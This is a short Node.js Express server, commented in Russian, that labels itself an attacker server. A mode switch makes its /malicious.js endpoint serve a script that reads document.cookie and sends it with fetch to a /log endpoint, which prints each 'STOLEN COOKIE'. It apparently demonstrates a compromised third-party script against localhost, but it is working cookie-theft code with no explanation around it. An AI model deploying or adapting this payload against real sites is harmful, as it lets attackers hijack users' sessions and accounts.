const express = require("express");
const app = express();

let mode = "normal"; // normal | breach

app.get("/mode/:m", (req, res) => {
  mode = req.params.m;
  res.send("Attacker mode: " + mode);
});

// 🧨 вредоносный JS
app.get("/malicious.js", (req, res) => {
  res.setHeader("Content-Type", "application/javascript");

  if (mode === "breach") {
    res.send(`
      const stolenCookie = document.cookie;
      fetch("http://localhost:5000/log?data=" + stolenCookie);
      console.log("Cookie sent to attacker!");
    `);
  } else {
    res.send(`console.log("Safe script loaded");`);
  }
});

// 🧾 лог украденных cookies
app.get("/log", (req, res) => {
  console.log("STOLEN COOKIE:", req.query.data);
  res.send("OK");
});

app.listen(5000, () => {
  console.log("Attacker running on http://localhost:5000");
});